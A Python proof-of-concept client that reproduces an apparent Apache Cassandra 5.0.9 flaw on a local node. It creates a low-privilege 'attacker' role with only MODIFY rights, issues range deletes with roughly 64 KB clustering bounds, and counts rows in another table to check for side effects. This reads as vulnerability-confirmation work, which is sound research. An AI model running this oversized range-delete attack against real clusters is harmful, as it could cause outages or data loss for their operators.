#!/usr/bin/env python3
# Range-delete 64K confirm run client (2026-12-12). Uses the Python driver bundled in the 5.0.9 binary distribution
# (lib/cassandra-driver-internal-only-3.29.0.zip, as cqlsh does). Native protocol, loopback, PlainTextAuthProvider.
#   cl.py <cassandra_home> <mode> [args]
#   admin-setup             superuser: ks, ks.m (pk int, ck text, v int, PK (pk, ck)), ks.other (k int PK, v text),
#                           role attacker (not superuser) with ONLY MODIFY on ks.m; prints the attacker's permissions
#   noselect                attacker: SELECT on ks.m (expect Unauthorized: SELECT not held)
#   delete <n>              attacker: prepared DELETE FROM ks.m WHERE pk = 7 AND ck >= ? AND ck <= ? with bounds of n bytes
#                           ('y' * (n-1) + 'a', 'y' * (n-1) + 'b'), CL ONE; prints OK or the error, and any client warnings
#   rows <from> <k>         attacker: k INSERTs into ks.m pk = 1, ck = 'r%06d'
#   insert <n>              attacker: INSERT INTO ks.m (pk, ck, v) VALUES (8, ?, 1) with an n-byte ck
#   other <from> <k>        superuser: k INSERTs into ks.other
#   count                   superuser: count of ks.m pk = 1 and of ks.other
import sys, os, glob, time
HOME = sys.argv[1]
z = glob.glob(os.path.join(HOME, 'lib', 'cassandra-driver-internal-only-*.zip'))[0]
ver = os.path.splitext(os.path.basename(z))[0][len('cassandra-driver-internal-only-'):]
sys.path.insert(0, os.path.join(z, 'cassandra-driver-' + ver))
for lib in ('pure_sasl', 'geomet', 'six', 'futures', 'wcwidth', 'pyasyncore'):
    for f in glob.glob(os.path.join(HOME, 'lib', lib + '*.zip')):
        sys.path.insert(1, f)
import logging
logging.basicConfig(level=logging.CRITICAL)
from cassandra.cluster import Cluster
from cassandra.auth import PlainTextAuthProvider
from cassandra import ConsistencyLevel
from cassandra.query import SimpleStatement

ROLES = {'cassandra': 'cassandra', 'attacker': 'atk-rd64k'}

def session(role, tries=40):
    last = None
    for i in range(tries):
        try:
            c = Cluster(['127.0.0.1'], port=9042, auth_provider=PlainTextAuthProvider(role, ROLES[role]),
                        protocol_version=5, connect_timeout=10, control_connection_timeout=10)
            s = c.connect()
            s.default_timeout = 60
            return c, s
        except Exception as e:
            last = e
            print('login %s retry %d: %s' % (role, i, type(e).__name__), flush=True)
            time.sleep(3)
    raise last

def msg(e):
    return '%s: %s' % (type(e).__name__, str(e)[:300])

def big(n, last):
    return 'y' * (n - 1) + last

mode = sys.argv[2]; a = sys.argv[3:]
if mode == 'admin-setup':
    c, s = session('cassandra')
    for q in ["CREATE ROLE IF NOT EXISTS attacker WITH PASSWORD = 'atk-rd64k' AND LOGIN = true AND SUPERUSER = false",
              "CREATE KEYSPACE IF NOT EXISTS ks WITH replication = {'class':'SimpleStrategy','replication_factor':1}",
              "CREATE TABLE IF NOT EXISTS ks.m (pk int, ck text, v int, PRIMARY KEY (pk, ck))",
              "CREATE TABLE IF NOT EXISTS ks.other (k int PRIMARY KEY, v text)",
              "GRANT MODIFY ON TABLE ks.m TO attacker"]:
        s.execute(q); print('admin:', q.replace("'atk-rd64k'", "'...'"))
    for r in s.execute("LIST ALL PERMISSIONS OF attacker"):
        print('perm attacker:', r.resource, r.permission)
    for r in s.execute("SELECT role, is_superuser, can_login, member_of FROM system_auth.roles"):
        print('role', r.role, 'superuser=%s login=%s member_of=%s' % (r.is_superuser, r.can_login, r.member_of))
elif mode == 'noselect':
    c, s = session('attacker')
    try:
        rs = s.execute("SELECT * FROM ks.m WHERE pk = 7"); print('attacker SELECT ks.m -> OK (unexpected) rows=%d' % len(list(rs)))
    except Exception as e:
        print('attacker SELECT ks.m ->', msg(e))
elif mode == 'delete':
    n = int(a[0]); c, s = session('attacker')
    p = s.prepare("DELETE FROM ks.m WHERE pk = 7 AND ck >= ? AND ck <= ?"); p.consistency_level = ConsistencyLevel.ONE
    try:
        f = s.execute_async(p, (big(n, 'a'), big(n, 'b'))); f.result()
        print('attacker range delete bound %d B (utf8 %d B) -> OK warnings=%s' % (n, len(big(n, 'a').encode()), f.warnings))
    except Exception as e:
        print('attacker range delete bound %d B -> %s' % (n, msg(e)))
elif mode == 'rows':
    fr, k = int(a[0]), int(a[1]); c, s = session('attacker')
    p = s.prepare("INSERT INTO ks.m (pk, ck, v) VALUES (1, ?, ?)"); err = 0
    for i in range(fr, fr + k):
        try: s.execute(p, ('r%06d' % i, i))
        except Exception as e: err += 1; print('row err', msg(e))
    print('attacker rows ks.m pk=1 from=%d k=%d errors=%d' % (fr, k, err))
elif mode == 'insert':
    n = int(a[0]); c, s = session('attacker')
    try:
        p = s.prepare("INSERT INTO ks.m (pk, ck, v) VALUES (8, ?, 1)")
        s.execute(p, (big(n, 'a'),)); print('attacker INSERT ck %d B -> OK' % n)
    except Exception as e:
        print('attacker INSERT ck %d B -> %s' % (n, msg(e)))
elif mode == 'other':
    fr, k = int(a[0]), int(a[1]); c, s = session('cassandra')
    p = s.prepare("INSERT INTO ks.other (k, v) VALUES (?, ?)")
    for i in range(fr, fr + k): s.execute(p, (i, 'v%06d' % i))
    print('admin rows ks.other from=%d k=%d' % (fr, k))
elif mode == 'count':
    c, s = session('cassandra')
    m = s.execute("SELECT count(*) FROM ks.m WHERE pk = 1").one()[0]
    o = s.execute("SELECT count(*) FROM ks.other").one()[0]
    print('count ks.m pk=1: %d  ks.other: %d' % (m, o))
else:
    sys.exit('bad mode ' + mode)
c.shutdown()
